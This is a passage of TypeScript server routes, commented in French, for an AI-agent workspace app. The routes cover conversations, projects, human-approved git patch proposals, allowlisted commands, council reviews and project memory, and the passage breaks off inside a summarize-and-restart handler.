  app.post("/api/connectors/:id/health", async (req) => {
    const { id } = req.params as { id: string };
    const c = getConnector(id);
    if (!c) return { error: "Connecteur inconnu" };
    await probeConnectorInference(c);
    return connectorInfo(c, true);
  });

  app.post("/api/connectors/:id/killswitch", async (req) => {
    const { id } = req.params as { id: string };
    const { killed } = (req.body ?? {}) as { killed?: boolean };
    setKilled(id, killed === true);
    log("connector", { id, killSwitch: killed === true });
    insertAuditEvent("connector.killswitch", "user", { id, killed: killed === true });
    return { ok: true };
  });

  app.post("/api/connectors/:id/cooldown/clear", async (req) => {
    const { id } = req.params as { id: string };
    clearCooldown(id);
    return { ok: true };
  });

  app.get("/api/conversations", async (req, reply) => {
    const { scope = "active", limit, offset } = req.query as { scope?: unknown; limit?: unknown; offset?: unknown };
    if (scope !== "active" && scope !== "archived") {
      return reply.code(400).send({ error: "scope doit valoir active ou archived" });
    }
    if (limit === undefined && offset === undefined) return { conversations: listConversationsByScope(scope) };
    const pageSize = parsePageInteger(limit, 50);
    const start = parsePageInteger(offset, 0);
    if (!Number.isSafeInteger(pageSize) || pageSize < 1 || pageSize > 500) {
      return reply.code(400).send({ error: "limit doit être un entier entre 1 et 500" });
    }
    if (!Number.isSafeInteger(start) || start < 0) {
      return reply.code(400).send({ error: "offset doit être un entier positif ou nul dans la plage des entiers sûrs" });
    }
    return { conversations: listConversationsByScope(scope, { limit: pageSize, offset: start }) };
  });

  app.post("/api/conversations", async (req, reply) => {
    const b = (req.body ?? {}) as {
      title?: string;
      mode?: "direct" | "group" | "debate" | "discussion";
      projectId?: string | null;
    };
    if (b.projectId != null) {
      const project = typeof b.projectId === "string" ? getProject(b.projectId) : null;
      if (!project || project.archived_at) return reply.code(404).send({ error: "Projet actif introuvable." });
    }
    return createConversation(
      b.title || "Nouvelle conversation",
      b.mode || "direct",
      b.projectId ?? null,
    );
  });

  // --- Projets persistants -----------------------------------------------
  app.get("/api/projects", async (req, reply) => {
    const { scope } = { scope: "active", ...(req.query as { scope?: string }) };
    if (scope !== "active" && scope !== "archived" && scope !== "all") {
      return reply.code(400).send({ error: "scope doit valoir active, archived ou all" });
    }
    return { projects: listProjects(scope) };
  });

  /**
   * PR2 — création projet enrichie.
   * Body : { name, slug?, color?, rootPath? }
   *  - Si `slug` fourni : validation regex + 409 si déjà pris.
   *  - Sinon : slugify(name) + suffix -2/-3 auto si collision.
   *  - Création du repo sous /var/lib/boby/projects/<slug>/repo + git init.
   *  - Persistance du repo_path canonique en DB.
   */
  app.post("/api/projects", async (req, reply) => {
    const b = (req.body ?? {}) as {
      name?: string;
      slug?: string;
      rootPath?: string | null;
      color?: string;
    };
    if (!b.name || typeof b.name !== "string" || b.name.trim() === "") {
      return reply.code(400).send({ error: "name requis" });
    }
    const name = b.name.trim();

    let slug: string;
    if (typeof b.slug === "string" && b.slug.length > 0) {
      // Slug explicite : valider + check conflit dur (pas de suffix auto).
      try {
        validateSlug(b.slug);
      } catch (err) {
        return reply.code(400).send({
          error: "slug invalide",
          detail: err instanceof SlugError ? err.message : String(err),
        });
      }
      if (getProjectBySlug(b.slug)) {
        return reply.code(409).send({ error: "slug déjà pris", slug: b.slug });
      }
      slug = b.slug;
    } else {
      // Slug auto depuis le nom : slugify + collision suffix -2/-3.
      try {
        slug = nextAvailableSlug(slugify(name));
      } catch (err) {
        if (err instanceof SlugError) return reply.code(409).send({ error: "Les identifiants disponibles pour ce nom sont déjà pris. Choisissez un autre nom." });
        return reply.code(500).send({
          error: "impossible de générer un slug",
          detail: err instanceof Error ? err.message : String(err),
        });
      }
    }

    // Provisioning workspace : mkdir + git init + realpath check.
    let repoPath: string;
    try {
      repoPath = await ensureRepoExists(slug, true);
    } catch (err) {
      if (err instanceof PathTraversalError) {
        return reply.code(400).send({ error: "path traversal détecté", detail: err.message });
      }
      if ((err as NodeJS.ErrnoException).code === "EEXIST") return reply.code(409).send({ error: "Dossier de projet déjà réservé.", slug });
      return reply.code(500).send({
        error: "provisioning workspace échoué",
        detail: err instanceof Error ? err.message : String(err),
      });
    }

    const p = createProject(name, b.rootPath ?? null, b.color, slug, repoPath);
    insertAuditEvent("project.create", "user", {
      projectId: p.id,
      name: p.name,
      slug: p.slug,
      repoPath: p.repo_path,
    });
    return p;
  });

  app.get("/api/projects/:id", async (req, reply) => {
    const { id } = req.params as { id: string };
    const p = getProject(id);
    if (!p) return reply.code(404).send({ error: "Projet introuvable" });
    return { project: p, conversations: conversationsForProject(id) };
  });

  app.put("/api/projects/:id", async (req, reply) => {
    const { id } = req.params as { id: string };
    const b = (req.body ?? {}) as { name?: string; root_path?: string | null; color?: string };
    const ok = updateProject(id, b);
    if (!ok) return reply.code(404).send({ error: "Projet introuvable ou rien à modifier" });
    return getProject(id);
  });

  app.post("/api/projects/:id/archive", async (req, reply) => {
    const { id } = req.params as { id: string };
    const body = req.body;
    if (!body || typeof body !== "object" || Array.isArray(body) || typeof (body as { archived?: unknown }).archived !== "boolean") {
      return reply.code(400).send({ error: "archived doit être un booléen" });
    }
    const archived = (body as { archived: boolean }).archived;
    const ok = setProjectArchived(id, archived);
    if (!ok) return reply.code(404).send({ error: "Projet introuvable" });
    insertAuditEvent(archived ? "project.archive" : "project.restore", "user", { projectId: id });
    return { ok: true };
  });

  // Suppression définitive : seulement un projet déjà archivé, et sur accord explicite.
  app.delete("/api/projects/:id", async (req, reply) => {
    const id = (req.params as { id?: string }).id ?? "";
    if ((req.body as { confirm?: unknown } | null)?.confirm !== true) return reply.code(400).send({ ok: false, error: "Accord manquant." });
    const { deleteProjectForever } = await import("./project_delete.ts");
    const r = deleteProjectForever(id);
    if (r.outcome !== "deleted") {
      const refus = {
        missing: [404, "Projet introuvable"],
        not_archived: [409, "Archivez d'abord ce projet."],
        busy: [409, "Une construction est en cours : arrêtez-la d'abord."],
        protected: [409, "Ce projet garde un historique protégé : il ne peut pas être effacé."],
      } as const;
      return reply.code(refus[r.outcome][0]).send({ ok: false, error: refus[r.outcome][1] });
    }
    insertAuditEvent("project.delete", "user", { projectId: id });
    return reply.send({ ok: true, keptFolder: r.keptFolder });
  });

  /**
   * PR2 — diff actuel du workspace du projet (git diff HEAD).
   * Read-only : ne touche jamais le repo. Renvoie {head, diff} pour que
   * l'UI affiche le diff complet en vue d'approval.
   */
  app.get("/api/projects/:id/diff", async (req, reply) => {
    const { id } = req.params as { id: string };
    const p = getProject(id);
    if (!p) return reply.code(404).send({ error: "Projet introuvable" });
    if (!p.repo_path) {
      return reply.code(409).send({
        error: "projet sans repo_path (créé avant PR2 ?)",
      });
    }
    try {
      const head = await getRepoHead(p.repo_path);
      const diff = await getRepoDiff(p.repo_path);
      return { head, diff, repoPath: p.repo_path };
    } catch (err) {
      return reply.code(500).send({
        error: "git diff a échoué",
        detail: err instanceof Error ? err.message : String(err),
      });
    }
  });

  /**
   * PR2 — patch proposals (état applicatif en DB, pas d'application disque).
   * Bibi (ou un agent, en PR3) crée un patch proposal contenant un diff
   * unifié textuel. Le patch reste `pending` jusqu'à approval/rejet humain.
   * PR2 N'APPLIQUE PAS le diff sur disque — c'est PR3.
   */
  app.post("/api/projects/:id/patches", async (req, reply) => {
    const { id } = req.params as { id: string };
    const p = getProject(id);
    if (!p) return reply.code(404).send({ error: "Projet introuvable" });
    const b = (req.body ?? {}) as {
      title?: string;
      diff?: string;
      author?: string;
    };
    if (!b.title || typeof b.title !== "string" || b.title.trim() === "") {
      return reply.code(400).send({ error: "title requis" });
    }
    if (!b.diff || typeof b.diff !== "string" || b.diff.length === 0) {
      return reply.code(400).send({ error: "diff requis (chaîne non vide)" });
    }
    const baseRef = p.repo_path ? await getRepoHead(p.repo_path).catch(() => null) : null;
    const patch = createPatchProposal({
      projectId: id,
      title: b.title.trim(),
      diffText: b.diff,
      baseRef,
      author: typeof b.author === "string" ? b.author : "user",
    });
    insertAuditEvent("patch.proposal.created", "user", {
      patchId: patch.id,
      projectId: id,
      title: patch.title,
      baseRef,
      diffSize: patch.diff_text.length,
    });
    return patch;
  });

  app.get("/api/projects/:id/patches", async (req, reply) => {
    const { id } = req.params as { id: string };
    const p = getProject(id);
    if (!p) return reply.code(404).send({ error: "Projet introuvable" });
    return { patches: listPatchProposals(id) };
  });

  app.post("/api/patches/:patchId/approve", async (req, reply) => {
    const { patchId } = req.params as { patchId: string };
    const p = getPatchProposal(patchId);
    if (!p) return reply.code(404).send({ error: "Patch introuvable" });
    if (p.status !== "pending") {
      return reply.code(409).send({ error: "patch déjà décidé", status: p.status });
    }
    const { reason } = (req.body ?? {}) as { reason?: string };
    const ok = decidePatchProposal(patchId, "approved", reason ?? null);
    if (!ok) return reply.code(409).send({ error: "décision concurrente détectée" });
    insertAuditEvent("patch.proposal.approved", "user", {
      patchId,
      projectId: p.project_id,
      reason: reason ?? null,
    });
    // NB : PR2 N'APPLIQUE PAS le patch sur disque — c'est PR3.
    // L'état applicatif est juste mis à jour en DB.
    return { ok: true, applied: false, note: "Approval enregistrée. L'application disque est dans PR3." };
  });

  app.post("/api/patches/:patchId/reject", async (req, reply) => {
    const { patchId } = req.params as { patchId: string };
    const p = getPatchProposal(patchId);
    if (!p) return reply.code(404).send({ error: "Patch introuvable" });
    if (p.status !== "pending") {
      return reply.code(409).send({ error: "patch déjà décidé", status: p.status });
    }
    const { reason } = (req.body ?? {}) as { reason?: string };
    const ok = decidePatchProposal(patchId, "rejected", reason ?? null);
    if (!ok) return reply.code(409).send({ error: "décision concurrente détectée" });
    insertAuditEvent("patch.proposal.rejected", "user", {
      patchId,
      projectId: p.project_id,
      reason: reason ?? null,
    });
    return { ok: true };
  });

  app.get("/api/patches/:patchId", async (req, reply) => {
    const { patchId } = req.params as { patchId: string };
    const p = getPatchProposal(patchId);
    if (!p) return reply.code(404).send({ error: "Patch introuvable" });
    return p;
  });

  // --- PR3 : sandbox status (toujours accessible, info diagnostique) -----
  app.get("/api/sandbox/status", async () => getSandboxStatus());

  // Action humaine explicite : aucun nettoyage automatique au démarrage.
  app.post("/api/worktrees/:jobId/quarantine", async (req, reply) => {
    const jobId = (req.params as { jobId?: string }).jobId ?? "";
    const job = getJob(jobId);
    const decision = quarantineJobDecision(job);
    if (!decision.allowed) {
      return reply.code(409).send({ ok: false, error: decision.error, reason: "run actif rattaché" });
    }
    try {
      const result = quarantineOrphanWorktree(jobId, {}, (event) => {
        insertAuditEvent("worktree.orphan.quarantined", "user", event);
      });
      return reply.code(result.quarantined ? 200 : 409).send({ ok: result.quarantined, ...result });
    } catch (error) {
      return reply.code(400).send({ ok: false, error: error instanceof Error ? error.message : String(error) });
    }
  });

  // --- PR3 : commandes allowlistées dans le workspace projet -------------
  // Liste des commandes autorisées (pour l'UI).
  app.get("/api/projects/:id/commands", async (req, reply) => {
    const { id } = req.params as { id: string };
    const p = getProject(id);
    if (!p) return reply.code(404).send({ error: "Projet introuvable" });
    return { allowlist: Array.from(ALLOWLIST_KEYS) };
  });

  // Exécute une commande allowlistée. Throws WriteRefusedError si une
  // condition manque → 403. exit_code≠0 reste 200 (info utile à l'UI).
  app.post("/api/projects/:id/commands", async (req, reply) => {
    const { id } = req.params as { id: string };
    const project = getProject(id);
    if (!project) return reply.code(404).send({ error: "Projet introuvable" });
    const { commandKey } = (req.body ?? {}) as { commandKey?: string };
    if (typeof commandKey !== "string" || commandKey.length === 0) {
      return reply.code(400).send({ error: "commandKey requis" });
    }
    try {
      const result = await runProjectCommand({
        project,
        commandKey,
        actor: "user",
      });
      return result;
    } catch (err) {
      if (err instanceof WriteRefusedError) {
        return reply.code(403).send({ error: err.reason, detail: err.detail });
      }
      // Détail loggé serveur, générique au client (fix audit info-disclosure).
      log("error", { msg: "command.runner.failed", error: err instanceof Error ? err.message : String(err) });
      return reply.code(500).send({ error: "command runner échoué", detail: "internal error" });
    }
  });

  // --- PR3 : council review d'un patch -----------------------------------
  // Lance claude+codex en parallèle sur le diff_text du patch et retourne
  // verdict agrégé + session complète. Informatif : Bibi reste seule juge.
  app.post("/api/patches/:patchId/review", async (req, reply) => {
    const { patchId } = req.params as { patchId: string };
    const patch = getPatchProposal(patchId);
    if (!patch) return reply.code(404).send({ error: "Patch introuvable" });
    try {
      const summary = await reviewPatchWithCouncil({
        patch,
        projectId: patch.project_id,
        actor: "user",
      });
      return {
        verdict: summary.verdict,
        sessionId: summary.session.id,
        summary: summary.session.summary,
        votes: summary.session.votes.map((v) => ({
          agent: v.agent,
          verdict: v.verdict,
          findings: v.findings,
          nextAction: v.nextAction,
        })),
      };
    } catch (err) {
      if (err instanceof CouncilAlreadyInFlightError) {
        return reply.code(409).send({ error: "review déjà en cours pour ce patch" });
      }
      log("error", { msg: "council.review.failed", error: err instanceof Error ? err.message : String(err) });
      return reply.code(500).send({ error: "council review échoué", detail: "internal error" });
    }
  });

  // --- PR3 : patch apply (commit, gated par toutes les conditions) -------
  // CRITIQUE : ne s'exécute QUE si toutes les conditions PR3 sont OK :
  //   - patch status = 'approved' (premier acte humain)
  //   - sandbox active (BOBY_SANDBOX_ACTIVE=true + Docker dispo)
  //   - repo_path realpath sous PROJECTS_ROOT
  //   - base_ref matche HEAD courant
  //   - git apply --check passe
  // Le POST lui-même est le SECOND acte humain (validation explicite Bibi).
  app.post("/api/patches/:patchId/apply", async (req, reply) => {
    const { patchId } = req.params as { patchId: string };
    const patch = getPatchProposal(patchId);
    if (!patch) return reply.code(404).send({ error: "Patch introuvable" });
    const project = getProject(patch.project_id);
    if (!project) return reply.code(404).send({ error: "Projet introuvable" });
    // Un onglet récent ne doit jamais convertir une récupération en application legacy.
    // Les reçus de la version suivante sont opaques : leur présence ferme cet ancien moteur.
    if (Object.hasOwn(req.body ?? {}, "reconcileOnly") || Object.hasOwn(req.body ?? {}, "expectedPreviousApplicationId") ||
        (db.prepare("SELECT 1 FROM sqlite_master WHERE type='table' AND name='patch_applications'").get() &&
         db.prepare("SELECT 1 FROM patch_applications LIMIT 1").get())) {
      return reply.code(409).send({ ok: false, code: "PATCH_PROTOCOL_REQUIRES_NEWER_VERSION",
        error: "Cette version ne peut pas appliquer les modifications conservées par la version suivante. Reprenez la version compatible." });
    }
    const { commitMessage, allowFlaggedDiff, allowBlockedVerdict, allowUnverified } = (req.body ?? {}) as {
      commitMessage?: string;
      allowFlaggedDiff?: boolean;
      allowBlockedVerdict?: boolean;
      allowUnverified?: boolean;
    };
    try {
      const result = await applyPatchProposal({
        project,
        patch,
        actor: "user",
        commitMessage: typeof commitMessage === "string" && commitMessage.length > 0
          ? commitMessage
          : undefined,
        // Overrides explicites (second acte humain) : forcer un diff flaggé
        // injection, et/ou forcer malgré un verdict council BLOCK. Audités.
        allowFlaggedDiff: allowFlaggedDiff === true,
        allowBlockedVerdict: allowBlockedVerdict === true,
        // Sans effet hors du mode « copie isolée sans cage » (vérifié dans applyPatchProposal).
        allowUnverified: allowUnverified === true,
      });
      return { ok: true, ...result };
    } catch (err) {
      if (err instanceof WriteRefusedError) {
        return reply.code(403).send({ error: err.reason, detail: err.detail });
      }
      if (err instanceof PatchApplyError) {
        return reply.code(409).send({ error: err.reason, detail: err.detail });
      }
      log("error", { msg: "patch.apply.failed", error: err instanceof Error ? err.message : String(err) });
      return reply.code(500).send({ error: "apply échoué", detail: "internal error" });
    }
  });

  // --- PR3 : work orders projet (réutilisation table existante) ----------
  app.get("/api/projects/:id/work-orders", async (req, reply) => {
    const { id } = req.params as { id: string };
    const p = getProject(id);
    if (!p) return reply.code(404).send({ error: "Projet introuvable" });
    return { workOrders: listProjectWorkOrders(id) };
  });

  app.post("/api/projects/:id/work-orders", async (req, reply) => {
    const { id } = req.params as { id: string };
    const p = getProject(id);
    if (!p) return reply.code(404).send({ error: "Projet introuvable" });
    const b = (req.body ?? {}) as {
      title?: string;
      goal?: string;
      assignedAgent?: string;
    };
    if (!b.title || typeof b.title !== "string") {
      return reply.code(400).send({ error: "title requis" });
    }
    if (!b.goal || typeof b.goal !== "string") {
      return reply.code(400).send({ error: "goal requis" });
    }
    const wo = insertProjectWorkOrder({
      projectId: id,
      title: b.title.trim(),
      goal: b.goal.trim(),
      assignedAgent: typeof b.assignedAgent === "string" ? b.assignedAgent : null,
    });
    insertAuditEvent("project.work_order.created", "user", {
      workOrderId: wo.id,
      projectId: id,
      title: b.title.trim(),
      assignedAgent: b.assignedAgent ?? null,
    });
    return wo;
  });

  // ===== PR4 — Project Memory V1 =====================================
  // Toutes les routes authed. Isolation projet stricte. Aucun item ne
  // devient `active` automatiquement (les agents proposent en draft).
  // Cf docs/PR4 + src/server/memory/.

  app.get("/api/memory/status", async () => ({
    ...memoryStatus(),
    kinds: MEMORY_KINDS,
    statuses: MEMORY_STATUSES,
  }));

  app.get("/api/projects/:id/memory", async (req, reply) => {
    const { id } = req.params as { id: string };
    const p = getProject(id);
    if (!p) return reply.code(404).send({ error: "Projet introuvable" });
    const q = req.query as Record<string, unknown>;
    if (q.kind !== undefined && (
      typeof q.kind !== "string" || !(MEMORY_KINDS as readonly string[]).includes(q.kind)
    )) {
      return reply.code(400).send({ error: "filtre kind invalide" });
    }
    if (q.status !== undefined && (
      typeof q.status !== "string" || (
        q.status !== "all" && !(MEMORY_STATUSES as readonly string[]).includes(q.status)
      )
    )) {
      return reply.code(400).send({ error: "filtre status invalide" });
    }
    if (q.source !== undefined && (
      typeof q.source !== "string" || !(MEMORY_SOURCE_TYPES as readonly string[]).includes(q.source)
    )) {
      return reply.code(400).send({ error: "filtre source invalide" });
    }
    const items = listMemoryItems({
      projectId: id,
      kind: (typeof q.kind === "string" && (MEMORY_KINDS as readonly string[]).includes(q.kind))
        ? (q.kind as (typeof MEMORY_KINDS)[number])
        : undefined,
      status: typeof q.status === "string" && q.status.length > 0
        ? (q.status as never)
        : undefined,
      sourceType: typeof q.source === "string" && q.source.length > 0
        ? (q.source as (typeof MEMORY_SOURCE_TYPES)[number])
        : undefined,
      limit: typeof q.limit === "string" && Number.isFinite(parseInt(q.limit, 10)) ? parseInt(q.limit, 10) : undefined,
    });
    return { items };
  });

  app.post("/api/projects/:id/memory", async (req, reply) => {
    const { id } = req.params as { id: string };
    const p = getProject(id);
    if (!p) return reply.code(404).send({ error: "Projet introuvable" });
    const b = (req.body ?? {}) as Record<string, unknown>;
    try {
      const item = createMemoryItem({
        projectId: id,
        kind: b.kind,
        title: b.title,
        content: b.content,
        sourceType: b.sourceType ?? b.source_type,
        sourceId: b.sourceId ?? b.source_id,
        confidence: b.confidence,
        status: b.status,
      });
      insertAuditEvent("memory.created", "user", {
        memoryId: item.id,
        projectId: id,
        kind: item.kind,
        sourceType: item.source_type,
        sourceId: item.source_id,
        status: item.status,
      });
      return item;
    } catch (err) {
      if (err instanceof MemoryValidationError) {
        return reply.code(400).send({ error: err.message, field: err.field });
      }
      throw err;
    }
  });

  app.get("/api/projects/:id/memory/search", async (req, reply) => {
    const { id } = req.params as { id: string };
    const p = getProject(id);
    if (!p) return reply.code(404).send({ error: "Projet introuvable" });
    const q = req.query as Record<string, unknown>;
    if (typeof q.q !== "string" || q.q.trim().length === 0) {
      return reply.code(400).send({ error: "query parameter `q` requis" });
    }
    if (q.kind !== undefined && (
      typeof q.kind !== "string" || !(MEMORY_KINDS as readonly string[]).includes(q.kind)
    )) {
      return reply.code(400).send({ error: "filtre kind invalide" });
    }
    if (q.status !== undefined && (
      typeof q.status !== "string" || (
        q.status !== "all" && !(MEMORY_STATUSES as readonly string[]).includes(q.status)
      )
    )) {
      return reply.code(400).send({ error: "filtre status invalide" });
    }
    if (q.source !== undefined && (
      typeof q.source !== "string" || !(MEMORY_SOURCE_TYPES as readonly string[]).includes(q.source)
    )) {
      return reply.code(400).send({ error: "filtre source invalide" });
    }
    const items = searchMemoryItems({
      projectId: id,
      query: q.q,
      status: typeof q.status === "string" && q.status.length > 0
        ? (q.status as never)
        : undefined,
      kind: typeof q.kind === "string" && q.kind.length > 0
        ? (q.kind as (typeof MEMORY_KINDS)[number])
        : undefined,
      sourceType: typeof q.source === "string" && q.source.length > 0
        ? (q.source as (typeof MEMORY_SOURCE_TYPES)[number])
        : undefined,
      limit: typeof q.limit === "string" && Number.isFinite(parseInt(q.limit, 10)) ? parseInt(q.limit, 10) : undefined,
    });
    return { items, ftsAvailable: memoryStatus().ftsAvailable };
  });

  /**
   * Context pack pour prompt agent. Inclut SEULEMENT les items active,
   * cap items/chars, citations internes. Isolation projet stricte.
   */
  app.get("/api/projects/:id/memory/context", async (req, reply) => {
    const { id } = req.params as { id: string };
    const p = getProject(id);
    if (!p) return reply.code(404).send({ error: "Projet introuvable" });
    const q = (req.query ?? {}) as { q?: string; maxItems?: string; maxChars?: string };
    const pack = getMemoryContextForProject(id, {
      query: typeof q.q === "string" ? q.q : undefined,
      maxItems: typeof q.maxItems === "string" && Number.isFinite(parseInt(q.maxItems, 10)) ? parseInt(q.maxItems, 10) : undefined,
      maxChars: typeof q.maxChars === "string" && Number.isFinite(parseInt(q.maxChars, 10)) ? parseInt(q.maxChars, 10) : undefined,
      touch: false, // /context endpoint = preview pour Bibi, pas un usage prompt réel
    });
    return {
      text: pack.text,
      itemIds: pack.items.map((i) => i.id),
      truncated: pack.truncated,
    };
  });

  app.post("/api/memory/:memoryId/archive", async (req, reply) => {
    const { memoryId } = req.params as { memoryId: string };
    const item = getMemoryItem(memoryId);
    if (!item) return reply.code(404).send({ error: "Memory item introuvable" });
    const ok = archiveMemoryItem(memoryId);
    if (!ok) return reply.code(409).send({ error: "déjà archived" });
    insertAuditEvent("memory.archived", "user", {
      memoryId,
      projectId: item.project_id,
      kind: item.kind,
    });
    return { ok: true };
  });

  app.post("/api/memory/:memoryId/activate", async (req, reply) => {
    const { memoryId } = req.params as { memoryId: string };
    const item = getMemoryItem(memoryId);
    if (!item) return reply.code(404).send({ error: "Memory item introuvable" });
    if (item.status !== "draft") {
      return reply.code(409).send({ error: "seul un draft peut être activé", status: item.status });
    }
    activateMemoryItem(memoryId);
    insertAuditEvent("memory.activated", "user", {
      memoryId,
      projectId: item.project_id,
      kind: item.kind,
    });
    return { ok: true };
  });

  /**
   * Supersede : remplace un memory existant par un nouveau. Body :
   *   { newItem: { kind, title, content, sourceType, sourceId?, confidence? } }
   * Le projectId du new est forcé à celui du old (anti cross-project).
   */
  app.post("/api/memory/:memoryId/supersede", async (req, reply) => {
    const { memoryId } = req.params as { memoryId: string };
    const old = getMemoryItem(memoryId);
    if (!old) return reply.code(404).send({ error: "Memory item introuvable" });
    const b = (req.body ?? {}) as { newItem?: Record<string, unknown> };
    if (!b.newItem || typeof b.newItem !== "object") {
      return reply.code(400).send({ error: "newItem requis (objet)" });
    }
    try {
      const r = supersedeMemoryItem({
        oldId: memoryId,
        newInput: {
          projectId: old.project_id,
          kind: b.newItem.kind,
          title: b.newItem.title,
          content: b.newItem.content,
          sourceType: b.newItem.sourceType ?? b.newItem.source_type,
          sourceId: b.newItem.sourceId ?? b.newItem.source_id,
          confidence: b.newItem.confidence,
        },
      });
      if (!r) return reply.code(409).send({ error: "supersede impossible (état invalide ou item introuvable)" });
      insertAuditEvent("memory.superseded", "user", {
        oldMemoryId: r.old.id,
        newMemoryId: r.new_.id,
        projectId: old.project_id,
      });
      return { ok: true, old: r.old, new: r.new_ };
    } catch (err) {
      if (err instanceof MemoryValidationError) {
        return reply.code(400).send({ error: err.message, field: err.field });
      }
      throw err;
    }
  });

  /**
   * From-message : crée un memory item à partir d'un message ou
   * conversation. Par défaut status='draft' (Bibi doit valider).
   * Body : { messageId | conversationId, kind, title, content, status? }.
   */
  app.post("/api/projects/:id/memory/from-message", async (req, reply) => {
    const { id } = req.params as { id: string };
    const p = getProject(id);
    if (!p) return reply.code(404).send({ error: "Projet introuvable" });
    const b = (req.body ?? {}) as Record<string, unknown>;
    const messageId = typeof b.messageId === "string" ? b.messageId : null;
    const conversationId = typeof b.conversationId === "string" ? b.conversationId : null;
    if (!messageId && !conversationId) {
      return reply.code(400).send({ error: "messageId ou conversationId requis" });
    }
    try {
      const item = createMemoryItem({
        projectId: id,
        kind: b.kind,
        title: b.title,
        content: b.content,
        sourceType: messageId ? "message" : "conversation",
        sourceId: messageId ?? conversationId,
        confidence: typeof b.confidence === "number" ? b.confidence : 0.8,
        // Par défaut draft (validation humaine obligatoire pour active).
        status: typeof b.status === "string" ? b.status : "draft",
      });
      insertAuditEvent("memory.created", "user", {
        memoryId: item.id,
        projectId: id,
        kind: item.kind,
        sourceType: item.source_type,
        sourceId: item.source_id,
        status: item.status,
      });
      return item;
    } catch (err) {
      if (err instanceof MemoryValidationError) {
        return reply.code(400).send({ error: err.message, field: err.field });
      }
      throw err;
    }
  });

  app.get("/api/memory/:memoryId", async (req, reply) => {
    const { memoryId } = req.params as { memoryId: string };
    const item = getMemoryItem(memoryId);
    if (!item) return reply.code(404).send({ error: "Memory item introuvable" });
    return item;
  });

  // Brief 2 v0.92.0 — Approve workflow lié à une conversation (mode boss).
  // Relai vers POST /api/workflows/:id/approve avec audit conversation.
  app.post("/api/conversations/:id/approve", async (req, reply) => {
    const { id: conversationId } = req.params as { id: string };
    const b = (req.body ?? {}) as { workflow_id?: string; confirm_id?: string; decision?: "approved" | "denied" };
    if (typeof b.workflow_id !== "string" || b.workflow_id.length === 0) {
      return reply.code(400).send({ ok: false, error: "workflow_id requis" });
    }
    const conv = getConversation(conversationId);
    if (!conv) return reply.code(404).send({ ok: false, error: "conversation introuvable" });

    const { decideConfirm: _decideConfirm } = await import("./mcp/gateway/human_confirm.ts");
    const { getWorkflow: _getWorkflow } = await import("./workflows/store.ts");
    const { execute: _execute } = await import("./workflows/executor.ts");

    const wf = _getWorkflow(b.workflow_id);
    if (!wf) return reply.code(404).send({ ok: false, error: "workflow introuvable" });

    const confirm_id = b.confirm_id ?? wf.confirm_id ?? "";
    if (!confirm_id) {
      return reply.code(400).send({ ok: false, error: "confirm_id requis (workflow sans pending)" });
    }
    // FAIL-CLOSED (fix audit) : helper partagé — n'approuve que sur "approved"
    // explicite (avant : tout sauf "denied" → approved, donc ce relai
    // conversation approuvait un step sur POST malformé).
    const decision = normalizeApprovalDecision(b.decision);
    // S.1 : approuver exige le checkpoint affiché, comme /api/workflows/:id/approve
    // (une confirmation réémise ne s'approuve que par son propre identifiant).
    if (decision === "approved" && b.confirm_id !== wf.confirm_id) {
      return reply.code(409).send({ ok: false, error: "confirm_id ne correspond pas au checkpoint actif de ce workflow" });
    }
    const r = _decideConfirm(confirm_id, wf.user_id, decision);
    insertAuditEvent("conversation.workflow.approve", "user", {
      conversationId,
      workflow_id: b.workflow_id,
      confirm_id,
      decision,
      ok: r.ok,
    });
    if (!r.ok) {
      return reply.code(400).send({ ok: false, error: r.error, final: r.final });
    }
    if (decision === "denied") {
      return reply.send({ ok: true, decision: "denied", workflow_id: b.workflow_id });
    }
    const exec = await _execute(b.workflow_id);
    return reply
      .code(exec.ok ? 200 : exec.needs_human ? 202 : 400)
      .send({ ok: exec.ok, workflow: exec.workflow, needs_human: exec.needs_human, error: exec.error });
  });

  app.patch("/api/conversations/:id", async (req, reply) => {
    const { id } = req.params as { id: string };
    // Toute la logique métier est extraite dans handlers/conversations.ts
    // pour être testable directement (audit A #25, smoke section [16]).
    const r = patchConversation(id, req.body);
    return reply.code(r.status).send(r.body);
  });

  // P1 #21 — archivage d'une conversation (réversible, aucun message détruit).
  app.post("/api/conversations/:id/archive", async (req, reply) => {
    const id = (req.params as { id?: string }).id ?? "";
    const body = req.body;
    if (body != null && (typeof body !== "object" || Array.isArray(body))) {
      return reply.code(400).send({ ok: false, error: "archived doit être un booléen" });
    }
    const value = (body ?? {}) as { archived?: unknown };
    if (value.archived !== undefined && typeof value.archived !== "boolean") {
      return reply.code(400).send({ ok: false, error: "archived doit être un booléen" });
    }
    const archived = value.archived ?? true;
    if (!setConversationArchived(id, archived)) {
      return reply.code(404).send({ ok: false, error: "Conversation introuvable" });
    }
    insertAuditEvent(archived ? "conversation.archive" : "conversation.restore", "user", { id });
    return reply.send({ ok: true, archived });
  });

  // Suppression définitive : seulement une discussion déjà archivée, et sur accord explicite.
  app.delete("/api/conversations/:id", async (req, reply) => {
    if (!isAuthed(req)) return reply.code(401).send({ ok: false, error: "Non autorisé" });
    const id = (req.params as { id?: string }).id ?? "";
    if ((req.body as { confirm?: unknown } | null)?.confirm !== true) return reply.code(400).send({ ok: false, error: "Accord manquant." });
    // Un tour encore tenu (réponse en cours, projet confié qui finit d'écrire après un arrêt) pourrait recréer ses fichiers.
    if (discussionControllers.has(id)) return reply.code(409).send({ ok: false, error: "Boby travaille encore dans cette discussion : attendez qu'il ait fini, puis réessayez." });
    const { deleteConversationForever } = await import("./conversation_delete.ts");
    const outcome = deleteConversationForever(id);
    if (outcome === "missing") return reply.code(404).send({ ok: false, error: "Conversation introuvable" });
    if (outcome === "not_archived") return reply.code(409).send({ ok: false, error: "Archivez d'abord cette discussion." });
    if (outcome === "running") return reply.code(409).send({ ok: false, error: "Un projet est encore en cours dans cette discussion : arrêtez-le d'abord." });
    insertAuditEvent("conversation.delete", "user", { id });
    return reply.send({ ok: true });
  });

  /**
   * Repart d'un résumé (audit ticket unique 2026-08-10, #48 et #49).
   *
   * Quand une conversation devient trop lourde, la seule issue était d'en
   * ouvrir une vide et de tout perdre. Ici on crée une conversation neuve,
   * amorcée par le résumé condensé de l'ancienne : le fil reste lisible, le
   * contexte repart à quelques milliers de caractères au lieu de centaines de
   * milliers. L'ancienne conversation n'est ni modifiée ni supprimée.
   */
  app.post("/api/conversations/:id/summarize-restart", async (req, reply) => {
    const { id } = req.params as { id: string };
    const conv = getConversation(id);
    if (!conv) return reply.code(404).send({ ok: false, error: "Conversation introuvable" });

    const source = listMessages(id);
    const turns = messagesToHistoryTurns(source);
    if (turns.length === 0) {
